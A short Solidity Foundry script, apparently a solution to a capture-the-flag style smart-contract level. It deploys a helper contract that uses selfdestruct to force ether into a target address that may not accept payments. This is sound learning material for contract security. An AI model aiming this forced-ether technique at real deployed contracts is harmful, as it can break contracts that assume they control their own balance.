// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

contract ForceSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address player = vm.addr(pk);

        vm.startBroadcast(pk);
        ForceAttack atk = new ForceAttack{value: 0.0001 ether}();
        atk.destroy(instance);
        vm.stopBroadcast();
    }
}

contract ForceAttack {
    constructor() payable {}

    function destroy(address instance) public {
        selfdestruct(payable(instance));
    }
}
